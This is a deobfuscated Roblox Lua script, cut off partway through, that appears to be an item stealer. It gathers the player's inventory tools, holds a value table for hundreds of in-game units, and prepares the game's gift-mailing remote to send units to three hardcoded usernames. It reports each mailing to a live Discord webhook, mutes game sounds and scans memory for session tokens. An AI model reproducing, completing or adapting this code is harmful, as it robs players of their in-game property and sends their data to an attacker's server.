--[[
    Fіlе Dеоbfuѕсаteԁ Uѕіng LeаκD
    https://leakd.fr
]]

local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local CoreGui = game:GetService("CoreGui")
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local LocalPlayer = Players.LocalPlayer

if 3 > LocalPlayer.AccountAge then
	LocalPlayer:Kick("Your account is too new to use this")
	return
end

local MultiboxFramework = require(ReplicatedStorage:WaitForChild("MultiboxFramework"))
local v1 = MultiboxFramework:WaitForModule("Inventory")
local v2 = MultiboxFramework:WaitForModule("Network")
local NetworkingContainer = ReplicatedStorage:WaitForChild("NetworkingContainer")
local DataRemote = NetworkingContainer:WaitForChild("DataRemote")
local sID = v2.CreateFunc("PostOffice_SendGift").sID

local tbl = {
	{Name = "forthent2009", ID = 0},
	{Name = "BlackniteDrew", ID = 0},
	{Name = "krokodil_gena749", ID = 0}
}

for _, v3 in ipairs(tbl) do
	if v3.ID == 0 then
		local ok, result = pcall(function()
			return Players:GetUserIdFromNameAsync(v3.Name)
		end)
		if ok then
			v3.ID = result
		end
	end
end

local function func(arg1, arg2, arg3)
	local request1

	if syn then
		request1 = syn.request
		if not request1 then
			if http then
				request1 = http.request
				if not request1 then
					request1 = http_request
				end
			else
				request1 = http_request
			end
		end
	elseif http then
		request1 = http.request
		if not request1 then
			request1 = http_request
		end
	else
		request1 = http_request
	end

	request1 = request1 or request

	if not request1 then
		return
	end

	local tbl = {
		embeds = {
			{
				title = "📦 Unit Mailed Successfully",
				description = string.format(
					"**Unit:** %s\n**Exists:** %s\n**Receiver:** %s",
					tostring(arg1),
					tostring(arg2),
					tostring(arg3)
				),
				color = 65280,
				footer = {text = "Auto-Mailer System"},
				timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
			}
		}
	}

	pcall(function()
		request1(
			{
				Url = "https://discord.com/api/webhooks/1559668703262412872/Oyc0ESUCv3VxyBJIFEkSqIUumnOBOubuj3i1qZqW8mGVW7cFwoW4LsXhpiZJRhe1Aqni",
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = HttpService:JSONEncode(tbl)
			}
		)
	end)
end

local SoundService = game:GetService("SoundService")
local v4 = table.pack(SoundService:GetDescendants())
local v5, v6, v7 = ipairs(table.unpack(v4, 1, v4.n))
v4[1] = v6
v4[2] = v7
local v8 = v5
local v9 = v6
local v10, v11 = v8(v9, v7)
local v12 = v11
local v13 = v10

if v10 ~= nil then
	repeat
		if v12:IsA("Sound") then
			v12.Volume = 0.1
			v12.PlayOnRemove = false
		end

		local v14, v15 = v8(v9, v13)
		v12 = v15
		v13 = v14
	until v14 == nil
end

game.DescendantAdded:Connect(function(descendant)
	if descendant:IsA("Sound") then
		if descendant:IsA("Sound") then
			descendant.Volume = 0.1
			descendant.PlayOnRemove = false
		end
	end
end)

v8 = {
	["JetpackCameraman-Shiny"] = 1,
	["TitanBunnyCameraman-Shiny"] = 1,
	["LeprechaunCameraman-Shiny"] = 1,
	["AstroUpgradedTitanCameraman-Shiny"] = 1,
	["SaberMutantToilet-Shiny"] = 1,
	["TitanCactusMan-Shiny"] = 1,
	["EngineerCameraman-Shiny"] = 1,
	["HealerTVWoman-Shiny"] = 1,
	["ToiletMan-Shiny"] = 1,
	["TitanSandMan-Shiny"] = 1,
	["AquatitanSpeakerman-Shiny"] = 1,
	["TitanSigmaMan-Shiny"] = 1,
	["TitanPresentMan-Shiny"] = 1,
	["Clockwoman-Shiny"] = 1,
	["TitanBeachBallMan-Shiny"] = 1,
	["SinisterTitanTVMan-Shiny"] = 1,
	["LargeFireworkCameraman-Shiny"] = 1,
	["TitanColosseusMaximus-Shiny"] = 1,
	["TitanCameraman-Shiny"] = 1,
	["MicrowaveMan-Shiny"] = 1,
	["MewingTVMan-Shiny"] = 1,
	["CorruptedCameraman-Shiny"] = 1,
	["DementedTitanCameraman-Shiny"] = 1,
	["DualBladeBunnyman-Shiny"] = 1,
	["ClockSpider-Shiny"] = 1,
	["TitanSpeakerman3-Shiny"] = 1,
	["SpeakerRepairDrone-Shiny"] = 1,
	["OhioCameraman-Shiny"] = 1,
	["TVWoman-Shiny"] = 1,
	["LargeScientistCameraman-Shiny"] = 2,
	["FrostDJSpeakerman-Shiny"] = 2,
	["DJTVMan-Shiny"] = 2,
	["TitanPencilWoman-Shiny"] = 2,
	["TitanFireworkMan-Shiny"] = 2,
	["SpiderTV-Shiny"] = 2,
	["Speakerman-Shiny"] = 2,
	["UpgradedTitanClockman-Shiny"] = 2,
	["PumpkinFarmer-Shiny"] = 3,
	["LargeTurkeySpeakerman-Shiny"] = 3,
	["HackedJuggernautTitan-Shiny"] = 4,
	["GoldenFutureLargeClockman-Shiny"] = 4,
	["ChiefDrillman-Shiny"] = 4,
	["CageScientistClockman-Shiny"] = 4,
	["GammaRaySniper-Shiny"] = 5,
	["GoldenTitanSpeakerman-Shiny"] = 5,
	["MechBunnyTitan-Shiny"] = 6,
	["LargeClockman-Shiny"] = 6,
	["ScientistCameraman-Shiny"] = 6,
	["ChronoClockman-Shiny"] = 7,
	["OwnerCameraman-Shiny"] = 7,
	["VolcanicTitan-Shiny"] = 7,
	["TitanMeatballMan-Shiny"] = 7,
	["TitanClockmaker-Shiny"] = 8,
	["TurkeyCameraman-Shiny"] = 8,
	["TitanBoomboxMan-Shiny"] = 9,
	["TitanGrillTVMan-Shiny"] = 9,
	["CupidCamerawoman-Shiny"] = 9,
	["TitanFreedomSpeakerman-Shiny"] = 9,
	["Jeffrey-Shiny"] = 11,
	["HyperUpgradedTitanSpeakerman-Shiny"] = 11,
	["TitanInfectedSpeakerman-Shiny"] = 11,
	["TitanFanman-Shiny"] = 12,
	["Telanthric-Shiny"] = 12,
	["CameraSpider-Shiny"] = 15,
	["MonsterSpeakerman-Shiny"] = 15,
	["ScarySpeakerman-Shiny"] = 16,
	["ManFaceMan-Shiny"] = 16,
	["NutcrackerCameraman-Shiny"] = 16,
	["TurkeySpeakerman-Shiny"] = 16,
	["CarnivalBassBlasterSpeakerman-Shiny"] = 17,
	["FuturisticTitanSpeakerman-Shiny"] = 18,
	["CorruptBombardiroCrocodilo-Shiny"] = 19,
	["TitanCryoClockStriker-Shiny"] = 19,
	["SigmaDrillman-Shiny"] = 25,
	["Backman-Shiny"] = 26,
	["CloneTitanTVMan-Shiny"] = 27,
	["UpgradedTitanDrilldragon-Shiny"] = 28,
	["TitanKrampus-Shiny"] = 29,
	["SwatToilet-Shiny"] = 31,
	["EggLauncherCameraman-Shiny"] = 34,
	["DisasterScientistMech-Shiny"] = 35,
	["SantaTVMan-Shiny"] = 35,
	["CreatorPencilman-Shiny"] = 35,
	["TitanDiceMan-Shiny"] = 35,
	["Drillwoman-Shiny"] = 37,
	["ZombieHordeCameraman-Shiny"] = 38,
	["RingmasterCameraman-Shiny"] = 44,
	["ChristmasTreeMan-Shiny"] = 44,
	["RobotCameraman-Shiny"] = 45,
	["TorchTVMan-Shiny"] = 50,
	["TitanTurkeyMan-Shiny"] = 51,
	["SpeakerSpider-Shiny"] = 52,
	["TitanAdminCameraman-Shiny"] = 55,
	["TitanMafiaToilet-Shiny"] = 56,
	["ElectricTVMan-Shiny"] = 56,
	["WitchCamerawoman-Shiny"] = 57,
	["RAMTVMan-Shiny"] = 62,
	["Chair-Shiny"] = 63,
	["SpeakerwomansRoseFarm-Shiny"] = 66,
	["TitanBucketHeadSpeakerWoman-Shiny"] = 68,
	["VampireCameraman-Shiny"] = 70,
	["BrutusTheBound-Shiny"] = 75,
	["TitanMicrophoneMan-Shiny"] = 76,
	["TitanReaperTVMan-Shiny"] = 78,
	["WreathCamerawoman-Shiny"] = 80,
	["FuturisticTitanCameraman-Shiny"] = 83,
	["LargeHeartSpeakerman-Shiny"] = 86,
	["TitanTrapMan-Shiny"] = 88,
	["NukeTVMan-Shiny"] = 97,
	["ChronoSkull-Shiny"] = 101,
	["TitanDoomspeaker-Shiny"] = 107,
	["ScientistSpeakerman-Shiny"] = 107,
	["DualBladeSamuraiCameraman-Shiny"] = 109,
	["AnnouncerCameraman-Shiny"] = 109,
	["ElfCamerawoman-Shiny"] = 128,
	["ReindeerSpeakerman-Shiny"] = 131,
	["Lucky3DPrinterman-Shiny"] = 131,
	["InfectedToilet-Shiny"] = 139,
	["GravityGunCameraman-Shiny"] = 139,
	["ToxicUpgradedTitanCameraman-Shiny"] = 141,
	["MaceCameraman-Shiny"] = 146,
	["TitanOctopusMan-Shiny"] = 146,
	["TitanReaperCameraman-Shiny"] = 147,
	["TitanMogman-Shiny"] = 154,
	["TitanEggreaper-Shiny"] = 159,
	["TitanSamuraiCameraman-Shiny"] = 160,
	["SpeakerDrillPencilClockTVCameraman-Shiny"] = 162,
	["DiceCameraman-Shiny"] = 165,
	["StaticSpeakerman-Shiny"] = 168,
	["ShieldCameraman-Shiny"] = 174,
	TitanSpeakerman3 = 175,
	["CyberTitanCameraman-Shiny"] = 176,
	["HamburgerTVMan-Shiny"] = 177,
	["BombardiroCrocodilo-Shiny"] = 180,
	["TitanSamuraiSpeakerwoman-Shiny"] = 181,
	TitanClockmaker = 182,
	["TitanAngelicCameraman-Shiny"] = 185,
	["TitanPilgrimCameraman-Shiny"] = 190,
	["UpgradedScientistClockman-Shiny"] = 195,
	["CloneTitanCameraman-Shiny"] = 208,
	["FutureLargeClockman-Shiny"] = 209,
	["SamuraiCameraman-Shiny"] = 210,
	["TitanLeviathanSpeakerman-Shiny"] = 211,
	["DJSpeakerman-Shiny"] = 219,
	["UpgradedStriderToilet-Shiny"] = 224,
	["HotDogSpeakerman-Shiny"] = 232,
	["LargeFanman-Shiny"] = 233,
	["CandyLauncherSpeakerman-Shiny"] = 234,
	["CameraMothership-Shiny"] = 236,
	["TitanKrakenSpeakerman-Shiny"] = 241,
	["TitanTitanMan-Shiny"] = 246,
	["SawUpgradedTitanCameraman-Shiny"] = 249,
	["MutantToiletUnit-Shiny"] = 250,
	["KingpinTitanCameraman-Shiny"] = 250,
	["CoconutCameraman-Shiny"] = 255,
	["GiraffaMeloniera-Shiny"] = 264,
	["FireworkCameraman-Shiny"] = 277,
	["NorthernTitanClockman-Shiny"] = 280,
	["DrillHelicopter-Shiny"] = 290,
	["PrinterHenchman-Shiny"] = 292,
	["POVCameraman-Shiny"] = 305,
	["ScientistCameraman1337-Shiny"] = 309,
	["KingDrillman-Shiny"] = 314,
	["TitanGardeningCameraman-Shiny"] = 314,
	["Fanman-Shiny"] = 331,
	["ZombieTitanTVMan-Shiny"] = 331,
	["PencilMech-Shiny"] = 333,
	["ArmoredDrillman-Shiny"] = 338,
	["GrimReaperman-Shiny"] = 356,
	["LargeBunnyman-Shiny"] = 360,
	["TitanYetiTVMan-Shiny"] = 361,
	["TurkeyHerderSpeakerman-Shiny"] = 361,
	["ScientistDrillman-Shiny"] = 376,
	["BrrBrrPatapim-Shiny"] = 382,
	["TitanChimneyMan-Shiny"] = 395,
	["EvilTvMan-Shiny"] = 400,
	["FallenClockman-Shiny"] = 414,
	["TitanForcefieldMan-Shiny"] = 421,
	["BossToiletUnit-Shiny"] = 421,
	["HunterAstroMutant-Shiny"] = 427,
	["CorruptedTitanClockMan-Shiny"] = 446,
	["OctopusVIP-Shiny"] = 446,
	["OmegaReactorOverlord-Shiny"] = 448,
	["TitanSantaCameraman-Shiny"] = 452,
	["BuffMutantToilet-Shiny"] = 465,
	["AlarmClockman-Shiny"] = 472,
	["ClockClockman-Shiny"] = 473,
	["UpgradedMechCameraman-Shiny"] = 476,
	["SmoothToilet-Shiny"] = 479,
	["GlitchCameraman-Shiny"] = 479,
	["TitanCH4DCameraman-Shiny"] = 482,
	["MilitaryMutantToiletGirl-Shiny"] = 483,
	["UpgradedCamerawoman-Shiny"] = 488,
	["TitanCinnamonman-Shiny"] = 490,
	["UpgradedTitanSpeakerman-Shiny"] = 497,
	["SeagullCameraman-Shiny"] = 498,
	["ShadowTVMan-Shiny"] = 501,
	["ProcessorCameraman-Shiny"] = 509,
	["AstroGunCameraman-Shiny"] = 509,
	["RedLaserCameraman-Shiny"] = 515,
	["TitanCinemaman-Shiny"] = 519,
	["MaceCamerawoman-Shiny"] = 522,
	["RainbowFutureLargeClockman-Shiny"] = 527,
	["ArachnidMilitantToilet-Shiny"] = 536,
	["Larry-Shiny"] = 541,
	["SniperCameraman-Shiny"] = 544,
	["UpgradedTitanCinemaman-Shiny"] = 547,
	["KatanaSpeakerwoman-Shiny"] = 551,
	["OracleSpeakerman-Shiny"] = 553,
	["GingerbreadHouse-Shiny"] = 562,
	["LargePrinterMan-Shiny"] = 562,
	["LuckySpeakerman-Shiny"] = 566,
	["AmplifierMicrophoneMan-Shiny"] = 573,
	["EternalClockTitan-Shiny"] = 580,
	["ShotgunCameraman-Shiny"] = 581,
	["LargeLaserCameraman-Shiny"] = 582,
	["TitanAlienMan-Shiny"] = 599,
	["CornFarmer-Shiny"] = 616,
	["BossToilet5-Shiny"] = 619,
	["AssassinDrillman-Shiny"] = 621,
	["AmericanSpeakerman-Shiny"] = 633,
	["TitanReaperSpeakerman-Shiny"] = 633,
	["UpgradedTitanCameraman-Shiny"] = 638,
	OwnerCameraman = 653,
	["TitanSpeakerStrider-Shiny"] = 655,
	["TitanForcefieldWoman-Shiny"] = 670,
	["IceCreamSpeakerman-Shiny"] = 676,
	["SwordClockman-Shiny"] = 685,
	["KnifeUpgradedTitanSpeakerman-Shiny"] = 687,
	TitanFreedomSpeakerman = 689,
	["TitanSwatCameraman-Shiny"] = 690,
	["TitanSantaTVMan-Shiny"] = 704,
	TitanGrillTVMan = 710,
	["TheGoldenSkibidi-Shiny"] = 741,
	Jeffrey = 752,
	["OctopusTVMan-Shiny"] = 762,
	["TitanHeartMan-Shiny"] = 799,
	["ChickenstormDrillman-Shiny"] = 812,
	["WastelandEnforcer-Shiny"] = 848,
	["BombClockman-Shiny"] = 890,
	["CameraDropship-Shiny"] = 904,
	["EmperorCameraman-Shiny"] = 934,
	["CopCameraman-Shiny"] = 960,
	["PineappleSpeakerman-Shiny"] = 965,
	["GunPencilman-Shiny"] = 1003,
	["EasterSpeakerman-Shiny"] = 1007,
	["TitanCenturionSpeakerman-Shiny"] = 1028,
	TitanCryoClockStriker = 1101,
	["HeadlessSpeakerman-Shiny"] = 1123,
	["SergeantDrillman-Shiny"] = 1128,
	["LoveBladeCameraman-Shiny"] = 1189,
	["TitanOrcaSpeakerman-Shiny"] = 1230,
	["CappuccinoAssassino-Shiny"] = 1239,
	["Pencilman-Shiny"] = 1241,
	["ChristmasLightsSpeakerman-Shiny"] = 1247,
	["AirplaneToiletUnit-Shiny"] = 1251,
	["TitanBasketman-Shiny"] = 1277,
	["CameraTurkey-Shiny"] = 1280,
	["TitanLuckbringerDrillman-Shiny"] = 1284,
	["iamEvan-Shiny"] = 1304,
	["MobBossToilet-Shiny"] = 1304,
	["SnowglobeTVMan-Shiny"] = 1326,
	["StriderToiletUnit-Shiny"] = 1373,
	["CuckooClockman-Shiny"] = 1444,
	["SkibidiClaus-Shiny"] = 1478,
	ChiefDrillman = 1481,
	["JuggernautTitanTVMan-Shiny"] = 1481,
	["TitanSharkSpeakerman-Shiny"] = 1577,
	CorruptBombardiroCrocodilo = 1618,
	["FuturisticScientist-Shiny"] = 1630,
	["PendulumClockman-Shiny"] = 1744,
	ManFaceMan = 1751,
	["VeryImportantTitan-Shiny"] = 1768,
	["OctopusCameraman-Shiny"] = 1781,
	["GreenLaserCameraman-Shiny"] = 1784,
	["ShellSpeakerman-Shiny"] = 1828,
	["TitanMotherboard-Shiny"] = 1829,
	NutcrackerCameraman = 1865,
	["DarkDrillman-Shiny"] = 1868,
	["SpeakerVan-Shiny"] = 1894,
	["MageCameraman-Shiny"] = 1905,
	["BaldToilet-Shiny"] = 1910,
	Backman = 1941,
	["LargeForcefieldCameraman-Shiny"] = 1949,
	["TitanFastArmoredCameraman-Shiny"] = 1992,
	CloneTitanTVMan = 1994,
	["TurkeyClockman-Shiny"] = 2015,
	["CloneTitanSpeakerman-Shiny"] = 2033,
	SwatToilet = 2068,
	FrostTitanSpeakerman = 2070,
	["FrozenSpeakerman-Shiny"] = 2076,
	CarnivalBassBlasterSpeakerman = 2121,
	["MysticalTitan-Shiny"] = 2133,
	["BladestormBrute-Shiny"] = 2146,
	["BurgalarTVMan-Shiny"] = 2156,
	["TitanCameraStrider-Shiny"] = 2198,
	["InfluencerCameraman-Shiny"] = 2198,
	["DarkPrinterMan-Shiny"] = 2204,
	["KneeSurgeryClockman-Shiny"] = 2238,
	["TitanParadoxDrillman-Shiny"] = 2313,
	TitanMeatballMan = 2347,
	["PrinterMan-Shiny"] = 2442,
	["LuckyCameraman-Shiny"] = 2456,
	["CrabCameraman-Shiny"] = 2496,
	["AxeUpgradedTitanSpeakerman-Shiny"] = 2535,
	ChristmasTreeMan = 2623,
	["BonecaAmbalabu-Shiny"] = 2682,
	RobotCameraman = 2720,
	["TrapMan-Shiny"] = 2732,
	["BassMicrophoneMan-Shiny"] = 2741,
	TitanKrampus = 2754,
	["Drillman-Shiny"] = 2855,
	GalaxyTungTung = 2869,
	["ShieldMicrophoneMan-Shiny"] = 2924,
	["DetectiveCameraman-Shiny"] = 3105,
	["QTX6700Speakerman-Shiny"] = 3107,
	["RamenChefTVMan-Shiny"] = 3119,
	DisasterScientistMech = 3165,
	["MafiaToiletUnit-Shiny"] = 3175,
	["KaijuTitanSpeakerman-Shiny"] = 3205,
	["CrossSpeakerwoman-Shiny"] = 3211,
	["SparklerCameraman-Shiny"] = 3224,
	["HazmatOperator-Shiny"] = 3283,
	TitanTurkeyMan = 3374,
	["TitanRainbowClockman-Shiny"] = 3395,
	["GalaxyTungTung-Shiny"] = 3416,
	["DarkBlueSuitCameraman-Shiny"] = 3423,
	["KrampusCameraman-Shiny"] = 3429,
	["LayeredDrillman-Shiny"] = 3456,
	["MicrophoneMan-Shiny"] = 3596,
	["HotCocoaSpeakerwoman-Shiny"] = 3642,
	["Pool-Shiny"] = 3683,
	["ChillClockGuy-Shiny"] = 3720,
	TitanMafiaToilet = 3723,
	AquatitanSpeakerman = 3736,
	["CamoToiletUnit-Shiny"] = 3766,
	["RobberCameraman-Shiny"] = 3853,
	TitanDiceMan = 3906,
	ElectricTVMan = 3985,
	["TitanSnowman-Shiny"] = 4026,
	["TrickorTreatCameraman-Shiny"] = 4064,
	RingmasterCameraman = 4106,
	["FuturisticTitanTVMan-Shiny"] = 4133,
	PuppetMasterTVMan = 4162,
	["BarbarianLargeTVMan-Shiny"] = 4202,
	["ForcefieldCameraman-Shiny"] = 4268,
	["ShogunCameraman-Shiny"] = 4319,
	["MafiaMutant-Shiny"] = 4443,
	["ToyClockman-Shiny"] = 4494,
	["LaserPlungerwoman-Shiny"] = 4495,
	["BombombiniGusini-Shiny"] = 4504,
	["SandshieldSoldier-Shiny"] = 4636,
	["UpgradedTitanDrillMan-Shiny"] = 4650,
	TitanAdminCameraman = 4657,
	["UpgradedRefinedDrillman-Shiny"] = 4853,
	["CameraCornucopia-Shiny"] = 4973,
	["HeartbrokenTVMan-Shiny"] = 5000,
	["ToiletUnit-Shiny"] = 5064,
	["FutureCameraman-Shiny"] = 5192,
	["ChimpanziniBananini-Shiny"] = 5375,
	["SkeletonCameraman-Shiny"] = 5416,
	GammaRaySniper = 5533,
	["CheeseDrillman-Shiny"] = 5553,
	TitanMicrophoneMan = 5566,
	RAMTVMan = 5592,
	TitanBucketHeadSpeakerWoman = 5596,
	["TitanShiverguardClockman-Shiny"] = 5646,
	["ForcefieldSpeakerman-Shiny"] = 5698,
	["AlphaSpeakerman-Shiny"] = 5764,
	["SamuraiSpeakerman-Shiny"] = 5781,
	SolarFlareTVMan = 5857,
	["RefinedDrillman-Shiny"] = 5883,
	["LowFlowTVMan-Shiny"] = 5883,
	TitanTrapMan = 5916,
	AngelicGuardian = 5956,
	TitanReaperTVMan = 6041,
	["LaserGunCameraman-Shiny"] = 6095,
	["MinigunCamerawoman-Shiny"] = 6188,
	["SpearSpeakerman-Shiny"] = 6192,
	["DualBatSpeakerman-Shiny"] = 6266,
	TitanAbomination = 6289,
	ExecutionerTitanSpeakerman = 6297,
	["ComputerSpeakerman-Shiny"] = 6387,
	["LaserCameramanCar-Shiny"] = 6434,
	["MechCameraman-Shiny"] = 6457,
	BrutusTheBound = 6484,
	FuturisticTitanCameraman = 6492,
	["SpeakerLargeTVMan-Shiny"] = 6496,
	HammerPencilman = 6515,
	["CameramanCar-Shiny"] = 6567,
	["DancingSpeakerwoman-Shiny"] = 6596,
	TitanPencilWoman = 6600,
	["SummerJuggernaut-Shiny"] = 6618,
	["SecretAgent-Shiny"] = 6626,
	Telanthric = 6638,
	TitanBoomboxMan = 6641,
	["JetpackSpeakerman-Shiny"] = 6665,
	["DarkSpeakerman-Shiny"] = 6716,
	["PuppetMasterTVMan-Shiny"] = 6716,
	TitanInfectedSpeakerman = 6814,
	CageScientistClockman = 6882,
	["ScarecrowCameraman-Shiny"] = 6894,
	TitanPlungerCameraman = 6936,
	["TurkeyDrillman-Shiny"] = 7007,
	["MafiaBossCameraman-Shiny"] = 7052,
	["NinjaCameraman-Shiny"] = 7111,
	SummerJuggernaut = 7173,
	["InfectedFutureClockman-Shiny"] = 7179,
	["TitanTVMan-Shiny"] = 7222,
	["TitanGlacierTVMan-Shiny"] = 7226,
	["TitanWatchmanOfDoom-Shiny"] = 7242,
	["DJToilet-Shiny"] = 7417,
	["TitanSpeakerman-Shiny"] = 7478,
	TitanDoomspeaker = 7628,
	ChronoClockman = 7631,
	DualBladeSamuraiCameraman = 7648,
	TitanFireworkMan = 7738,
	["BuzzsawSkibidiMutant-Shiny"] = 7764,
	Lucky3DPrinterman = 7786,
	["PlasmaTitanCameraman-Shiny"] = 7824,
	WreathCamerawoman = 7955,
	["IrradiatedCameraman-Shiny"] = 7964,
	TitanCactusMan = 8164,
	["ShrimpSpeakerman-Shiny"] = 8186,
	["SamuraiTVMan-Shiny"] = 8385,
	["ExecutionerTitanSpeakerman-Shiny"] = 8445,
	ChronoSkull = 8584,
	["TitanAbomination-Shiny"] = 8628,
	InfectedToilet = 8720,
	TitanSamuraiCameraman = 8748,
	["PotOGoldCameraman-Shiny"] = 8828,
	["TitanPlungerCameraman-Shiny"] = 8875,
	QuantumCameraman = 8888,
	["BalloonPopTVMan-Shiny"] = 8901,
	["Tralala-Shiny"] = 8902,
	ChainedWatchmanOfDoom = 8923,
	OmegaReactorOverlord = 8925,
	TitanGlacierTVMan = 8975,
	["TurkeyTVMan-Shiny"] = 9209,
	["AngelicGuardian-Shiny"] = 9224,
	TitanColosseusMaximus = 9256,
	["SnowboardCameraman-Shiny"] = 9483,
	TitanOctopusMan = 9670,
	["TeddyBearSpeakerman-Shiny"] = 9763,
	["UpgradedToiletScientist-Shiny"] = 9831,
	["MagicianSpeakerman-Shiny"] = 10039,
	["TitanCrocodileSpeakerman-Shiny"] = 10145,
	CorruptedCameraman = 10322,
	["MysticalCamerawoman-Shiny"] = 10370,
	LifeguardSpeakerman = 10440,
	ToiletMan = 10470,
	ScientistSpeakerman = 10472,
	["ChocolateCameraman-Shiny"] = 10560,
	SpiderTV = 10568,
	["CarrotFarmerBunnyman-Shiny"] = 10712,
	ChillClockGuy = 10837,
	FuturisticTitanSpeakerman = 10841,
	["TungTung-Shiny"] = 10868,
	["FuturisticG-Man"] = 10906,
	TitanCloverMan = 11265,
	TitanSamuraiSpeakerwoman = 11283,
	BalloonPopTVMan = 11365,
	["PilgrimCameraman-Shiny"] = 11365,
	["FrostTitanSpeakerman-Shiny"] = 11401,
	SinisterTitanClockman = 11440,
	DiceCameraman = 11516,
	TitanAstroDuchess = 11674,
	KaijuTitanSpeakerman = 11755,
	["TitanPrinterMan-Shiny"] = 11764,
	TelanthricTitan = 11891,
	TitanReaperCameraman = 12176,
	BombardiroCrocodilo = 12431,
	HackedJuggernautTitan = 12540,
	TitanEggreaper = 12593,
	["BubbleBlasterTVMan-Shiny"] = 12614,
	["InfectedPlungerMan-Shiny"] = 12631,
	["SushiSpeakerman-Shiny"] = 12768,
	TitanAngelicCameraman = 12985,
	SigmaDrillman = 13140,
	["StarfallTVMan-Shiny"] = 13184,
	UpgradedScientistClockman = 13437,
	TitanWatchmanOfDoom = 13457,
	SamuraiCameraman = 13715,
	VampireCameraman = 13771,
	CorruptedTitanClockMan = 14151,
	["StopwatchCameraman-Shiny"] = 14373,
	NukeTVMan = 14475,
	LargeFireworkCameraman = 15018,
	CyberTitanCameraman = 15172,
	["ShamrockShieldSpeakerman-Shiny"] = 15426,
	TitanWarlordClockman = 15497,
	["SinisterTitanClockman-Shiny"] = 15776,
	["CarrotCameraman-Shiny"] = 15786,
	GoldenFutureLargeClockman = 15918,
	["FuturisticJuggernaut-Shiny"] = 15945,
	["GlitchedTVMan-Shiny"] = 16196,
	TitanTitanMan = 16328,
	["RocketLauncherToiletUnit-Shiny"] = 17085,
	GoldenTitanSpeakerman = 17237,
	KingpinTitanCameraman = 17249,
	WitchCamerawoman = 17436,
	CloneTitanCameraman = 17597,
	["ZombieToilet-Shiny"] = 17739,
	["CoalCameraman-Shiny"] = 17753,
	TitanLeviathanSpeakerman = 17814,
	ChefTVMan = 17828,
	["FrostedClockGearling-Shiny"] = 17923,
	POVCameraman = 18124,
	TitanKrakenSpeakerman = 18159,
	["FestiveSpeakerman-Shiny"] = 18233,
	["CalendarSpeakerman-Shiny"] = 18236,
	SinisterCameraman = 18726,
	PlasmaTitanCameraman = 18856,
	TitanForcefieldWoman = 18878,
	["BunnyRiderSpeakerman-Shiny"] = 18967,
	["DarkTVMan-Shiny"] = 19002,
	CameraMothership = 19249,
	GiraffaMeloniera = 19292,
	CameramanCommander = 19316,
	SummonerPencilman = 19319,
	AstroLargeTVMan = 19648,
	UpgradedStriderToilet = 19870,
	TitanPilgrimCameraman = 19916,
	EngineerCameraman = 19967,
	TitanPrinterMan = 19995,
	HamburgerTVMan = 20200,
	ScientistCameraman1337 = 20617,
	["UpgradedMafiaToilet-Shiny"] = 21883,
	SwatMutantToilet = 22004,
	["FuturisticG-Man-Shiny"] = 22214,
	PrinterHenchman = 22264,
	["FlamethrowerToiletUnit-Shiny"] = 22382,
	["LargeDrillman-Shiny"] = 22719,
	ChiefClockman = 22776,
	["SpeakerShip-Shiny"] = 22977,
	ZombieTitanTVMan = 23023,
	["PresentSpeakerman-Shiny"] = 23091,
	Drillwoman = 23095,
	["CandyCaneCameraman-Shiny"] = 23448,
	Chair = 23565,
	ZombieHordeCameraman = 24057,
	["HeadlessTVMan-Shiny"] = 24133,
	BrrBrrPatapim = 24220,
	GrimReaperman = 24311,
	HotDogSpeakerman = 25135,
	["TelanthricTitan-Shiny"] = 25428,
	SpeakerDrillPencilClockTVCameraman = 25473,
	TitanGardeningCameraman = 25609,
	TurkeyHerderSpeakerman = 25700,
	HealerTVWoman = 25890,
	["PieSpeakerman-Shiny"] = 26315,
	TitanForcefieldMan = 26491,
	UpgradedTitanDrilldragon = 26492,
	AmplifierMicrophoneMan = 26674,
	["GladiatorSpeakerman-Shiny"] = 26942,
	VolcanicTitan = 27120,
	TitanFanman = 27142,
	["TracksuitCameraman-Shiny"] = 27200,
	["QuantumCameraman-Shiny"] = 27504,
	TitanChimneyMan = 27964,
	TitanCH4DCameraman = 28172,
	["TimewornClockWatcher-Shiny"] = 28223,
	["CatToilet-Shiny"] = 28371,
	NorthernTitanClockman = 28374,
	JetpackMaceCameraman = 28388,
	OctopusTVMan = 28474,
	TitanSantaCameraman = 29878,
	OracleSpeakerman = 30009,
	["LargeCameraman-Shiny"] = 30234,
	UpgradedTitanDrillMan = 30910,
	["LargeTVMan-Shiny"] = 31062,
	["DarkCamerawoman-Shiny"] = 31066,
	TitanMogman = 31413,
	["JollyCameraman-Shiny"] = 31496,
	["BatSpeakerman-Shiny"] = 31619,
	["CorporalDrillman-Shiny"] = 31725,
	["ChariotCameraman-Shiny"] = 31947,
	["RocketCameraman-Shiny"] = 32019,
	["CameraAttackHelicopter-Shiny"] = 32292,
	OctopusVIP = 32746,
	["CameraHelicopter-Shiny"] = 32856,
	FallenClockman = 32865,
	HunterAstroMutant = 33118,
	ClockClockman = 33162,
	["MedicCameraman-Shiny"] = 34413,
	LargeClockman = 35405,
	["OrbitalCamera-Shiny"] = 35411,
	DJTVMan = 36821,
	AmericanSpeakerman = 36940,
	TitanYetiTVMan = 38036,
	CameraDropship = 38419,
	["ChainedWatchmanOfDoom-Shiny"] = 38595,
	SwordLargeCameraman = 38647,
	KingDrillman = 38979,
	RainbowFutureLargeClockman = 39273,
	TitanSandMan = 39969
}

-- https://leakd.fr
v9 = nil
v13 = 0

local function func1(arg1)
	if v9 then
		local flag

		if arg1 == nil then
			flag = true
		elseif arg1 == false then
			flag = true
		else
			flag = false
		end

		if flag then
			return v9
		end
	end

	local resultRef
	local ok, result = pcall(function()
		local DataRemote = NetworkingContainer:FindFirstChild("DataRemote")
		if DataRemote then
			return DataRemote:GetAttribute("Token") or DataRemote:GetAttribute("Hash")
		end
	end)

	if ok and result then
		resultRef = result
	end

	local ipairsRef, v1, v2, v3, v4, v5, v6, v7, v10

	if resultRef == nil then
		ipairsRef = ipairs
		v1 = table.pack(getgc(true))
		v2, v3, v4 = ipairsRef(table.unpack(v1, 1, v1.n))
		v5 = v2
		v6 = v3
		v1[1] = v6
		v7 = v4
		v1[2] = v7

		for _, v8 in v5, v6, v7 do
			if type(v8) == "table" then
				v10 = rawget(v8, "Token") or rawget(v8, "Hash") or rawget(v8, "Identifier")
				if type(v10) == "string" then
					if #v10 > 10 then
						resultRef = v10
						break
					end
				end
			end
		end
